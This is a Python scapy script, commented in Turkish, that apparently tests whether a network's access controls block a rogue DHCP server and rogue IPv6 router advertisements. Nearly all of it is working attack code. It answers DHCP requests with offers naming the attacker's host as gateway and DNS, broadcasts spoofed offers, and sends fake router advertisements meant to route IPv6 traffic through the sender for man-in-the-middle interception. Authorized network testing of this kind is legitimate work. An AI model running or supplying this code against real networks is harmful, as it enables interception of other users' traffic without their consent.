"""
Son 2 test:
  C) Rogue DHCP server - port'tan DHCP discover goren olursa biz 'izinsiz' server olarak offer yollayabilir miyiz?
  D) Rogue IPv6 Router Advertisement - fake router olup diger IPv6 cihazlarini kendi uzerimize yonlendirebilir miyiz?
Admin lazim.
"""
import time, pathlib, random, threading
from scapy.all import (
    conf, get_if_list, get_if_hwaddr, sniff, sendp,
    Ether, ARP, IP, UDP, BOOTP, DHCP
)
from scapy.layers.inet6 import (
    IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr,
    ICMPv6NDOptPrefixInfo, ICMPv6NDOptRDNSS
)

# ── Configure these for your network ──
MY_IP = "192.168.1.200"
TARGET_MAC = None  # Set to your adapter MAC, or None for auto-detect

LOG = pathlib.Path(__file__).with_name("final_probe.log")

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")

LOG.write_text(f"=== FINAL PROBE {time.strftime('%Y-%m-%d %H:%M:%S')} ===\n", encoding="utf-8")

target_iface = None
my_mac = None
for ifname in get_if_list():
    try:
        m = get_if_hwaddr(ifname).lower().replace("-",":")
        if TARGET_MAC and m == TARGET_MAC.lower():
            target_iface = ifname; my_mac = m; break
        if not TARGET_MAC and "ethernet" in ifname.lower():
            target_iface = ifname; my_mac = m; break
    except Exception:
        pass

if not target_iface:
    target_iface = conf.iface
    my_mac = get_if_hwaddr(target_iface).lower().replace("-",":")

conf.iface = target_iface
log(f"Interface: {target_iface}  MAC: {my_mac}")

# -------------------------------------------------------------
# TEST C: Rogue DHCP server (pasif responder)
# -------------------------------------------------------------
log("")
log("=== C: Rogue DHCP server (40 sn, DHCP DISCOVER gorursek OFFER cevabi yolluyoruz) ===")
log("  Amac: NAC unauthorized porttan DHCP server ROL'une izin veriyor mu?")

dhcp_events = {"discovers": 0, "offers_sent": 0}

def handle_dhcp(pkt):
    if not (pkt.haslayer(DHCP) and pkt.haslayer(BOOTP)):
        return
    opts = {o[0]: o[1] for o in pkt[DHCP].options if isinstance(o, tuple)}
    msg_type = opts.get("message-type")
    if msg_type == 1:  # DISCOVER
        dhcp_events["discovers"] += 1
        client_mac = pkt[Ether].src
        xid = pkt[BOOTP].xid
        chaddr = pkt[BOOTP].chaddr
        log(f"  [!] DHCP DISCOVER yakalandi: client={client_mac} xid=0x{xid:08x}")
        # Rogue OFFER yolla
        offered_ip = MY_IP[:-1] + "99"  # e.g. 192.168.1.199
        offer = (
            Ether(src=my_mac, dst=client_mac) /
            IP(src=MY_IP, dst="255.255.255.255") /
            UDP(sport=67, dport=68) /
            BOOTP(op=2, yiaddr=offered_ip, siaddr=MY_IP,
                  chaddr=chaddr, xid=xid) /
            DHCP(options=[
                ("message-type", "offer"),
                ("server_id", MY_IP),
                ("subnet_mask", "255.255.255.0"),
                ("router", MY_IP),
                ("name_server", MY_IP),
                ("lease_time", 600),
                "end"
            ])
        )
        sendp(offer, iface=target_iface, verbose=0)
        dhcp_events["offers_sent"] += 1
        log(f"  [>] Rogue DHCP OFFER yollandi: client yeni GW={offered_ip}")

# 40 saniye dinle
sniff(iface=target_iface, timeout=40,
      lfilter=lambda p: p.haslayer(DHCP),
      prn=handle_dhcp, store=False)

log(f"  Toplam DISCOVER gorulen: {dhcp_events['discovers']}")
log(f"  Toplam rogue OFFER yollanan: {dhcp_events['offers_sent']}")
if dhcp_events["discovers"] == 0:
    log("  SONUC: 40 sn icinde DHCP DISCOVER yok (saglikli cihazlar renew yapmadi).")
    log("  Yine de biz offer yollayabilir miyiz test edildi degil. Spam offer deneyecegiz:")

    # Kendi broadcast OFFER'imizi yolla - normal cihaz ret eder cunku DISCOVER yapmadi
    # ama bu testin amaci: switch bizim port'tan DHCP server trafigine izin veriyor mu
    fake_offer = (
        Ether(src=my_mac, dst="ff:ff:ff:ff:ff:ff") /
        IP(src=MY_IP, dst="255.255.255.255") /
        UDP(sport=67, dport=68) /
        BOOTP(op=2, yiaddr=MY_IP[:-1] + "50", siaddr=MY_IP,
              chaddr=b"\x00"*6, xid=0xdeadbeef) /
        DHCP(options=[("message-type","offer"),("server_id",MY_IP),"end"])
    )
    for i in range(5):
        sendp(fake_offer, iface=target_iface, verbose=0)
        time.sleep(0.2)
    log("  5 adet broadcast OFFER gonderildi. Switch DHCP snooping varsa bunlari dropluyor olmali.")
    log("  Simdi DHCP snooping karsi cevap gelecek mi 10 sn dinliyoruz (ihlal uyarisi, vb)...")
    resp = sniff(iface=target_iface, timeout=10,
                 lfilter=lambda p: p.haslayer(ICMPv6ND_RA) or p.haslayer(DHCP) or (p.haslayer(ARP) and p[ARP].op==2))
    log(f"  Dinleme bitti, {len(resp)} paket geldi.")
else:
    log("  SONUC: Rogue DHCP yollandi. Eger NAC/switch DHCP snooping yoksa, BU BIR ZAFIYETTIR.")

# -------------------------------------------------------------
# TEST D: Rogue IPv6 Router Advertisement
# -------------------------------------------------------------
log("")
log("=== D: Rogue IPv6 Router Advertisement (10 sn x 3 RA, sonra 20 sn dinleme) ===")
log("  Amac: NAC IPv4'u korur ama IPv6'yi unutursa, biz IPv6 router olabilir miyiz?")
log("  Eger baskalari bizim RA'yi kabul ederse, tum IPv6 trafigini uzerimizden gecirtebiliriz (MITM).")

my_ll = f"fe80::{random.randint(0x1000,0xffff):x}:{random.randint(0x1000,0xffff):x}"
rogue_prefix = "2026:dead:beef::"

ra = (
    Ether(src=my_mac, dst="33:33:00:00:00:01") /       # all-nodes multicast
    IPv6(src=my_ll, dst="ff02::1", hlim=255) /
    ICMPv6ND_RA(chlim=64, routerlifetime=120, M=0, O=0) /
    ICMPv6NDOptSrcLLAddr(lladdr=my_mac) /
    ICMPv6NDOptPrefixInfo(prefixlen=64, prefix=rogue_prefix,
                          validlifetime=300, preferredlifetime=150,
                          L=1, A=1) /
    ICMPv6NDOptRDNSS(lifetime=300, dns=["2026:dead:beef::1"])
)

log(f"  Rogue router LL: {my_ll}")
log(f"  Rogue prefix: {rogue_prefix}/64")
log("  3 x RA yolluyorum...")
for i in range(3):
    sendp(ra, iface=target_iface, verbose=0)
    time.sleep(2)
log("  Gonderildi.")

log("  20 sn: baska cihazlar bizim prefix'imizi kullanmaya basladi mi, DAD (duplicate address detection) paketi var mi?")
rcv = sniff(iface=target_iface, timeout=20, store=True,
            lfilter=lambda p: p.haslayer(IPv6))
log(f"  Yakalanan IPv6 paket: {len(rcv)}")

prefix_bytes = bytes.fromhex("2026deadbeef")
hits = 0
for p in rcv:
    try:
        src = p[IPv6].src
        dst = p[IPv6].dst
        if src.lower().startswith("2026:dead:beef") or dst.lower().startswith("2026:dead:beef"):
            hits += 1
            log(f"    HIT: src={src} dst={dst}")
    except Exception:
        pass

if hits > 0:
    log(f"  SONUC: {hits} cihaz bizim prefix'imizi kabul etti! ROGUE RA CALISIYOR -> IPv6 MITM mumkun.")
else:
    log("  SONUC: Kimse rogue RA'ya cevap vermedi. Ya IPv6 yok, ya RA Guard devrede, ya cihazlar IPv6-only degil.")

log("")
log(f"=== BITTI === Log: {LOG}")
